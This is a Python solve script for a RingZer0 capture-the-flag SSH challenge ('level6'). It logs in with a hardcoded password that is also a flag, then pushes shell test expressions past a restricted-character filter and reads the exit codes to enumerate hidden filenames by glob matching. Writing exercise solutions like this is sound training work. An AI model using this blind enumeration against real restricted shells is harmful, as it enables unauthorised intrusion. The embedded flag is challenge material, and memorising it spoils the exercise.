#!/usr/bin/env python3
import os
import string
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"

# Characters safe to place literally in the level6 filter and useful for filenames.
ALPHABET = string.ascii_uppercase + string.digits + "aghijlmnoquvwxyz" + "_.-"
CLASS = "[A-Za-z0-9_.-]"


def read_until(chan, timeout=5.0):
    end = time.time() + timeout
    buf = []
    while time.time() < end:
        while chan.recv_ready():
            buf.append(chan.recv(8192).decode("utf-8", "replace"))
            text = "".join(buf)
            if "Your input:" in text:
                return text
        time.sleep(0.03)
    return "".join(buf)


def connect():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=PORT, username=USER, password=PASSWORD, look_for_keys=False, allow_agent=False, timeout=20)
    chan = client.invoke_shell(term="vt100", width=200, height=80)
    read_until(chan, 8.0)
    return client, chan


def status(chan, pattern):
    payload = f"[ -a {pattern} ]"
    chan.sendall(payload + "\n")
    out = read_until(chan)
    if "Restricted characters" in out:
        return "blocked", out
    if "Exit status: 0" in out:
        return "one", out
    if "Exit status: 1" in out:
        return "zero", out
    if "Exit status: 2" in out:
        return "many_or_syntax", out
    return "unknown", out


def refine(chan, prefix, remaining):
    if remaining == 0:
        st, _ = status(chan, prefix)
        return [prefix] if st == "one" else []
    out = []
    for ch in ALPHABET:
        pat = prefix + ch + CLASS * (remaining - 1)
        st, _ = status(chan, pat)
        if st == "one":
            out.extend(refine(chan, prefix + ch, remaining - 1))
        elif st == "many_or_syntax":
            # Split by fixing the next character further in recursive calls.
            out.extend(refine(chan, prefix + ch, remaining - 1))
    return out


def main():
    nonce = os.environ.get("VERIFY_NONCE", "glob-enum")
    print(f"NONCE={nonce}")
    client, chan = connect()
    found = []
    for n in range(1, 33):
        pat = CLASS * n
        st, sample = status(chan, pat)
        print(f"LEN={n} STATUS={st} SAMPLE={sample.replace(chr(13), '').replace(chr(10), '|')[:180]}")
        if st in {"one", "many_or_syntax"}:
            names = refine(chan, "", n)
            print(f"LEN={n} NAMES={names}")
            found.extend(names)
    chan.close()
    client.close()
    print(f"FOUND={found}")
    print(f"NONCE_ECHO={nonce}")


if __name__ == "__main__":
    main()
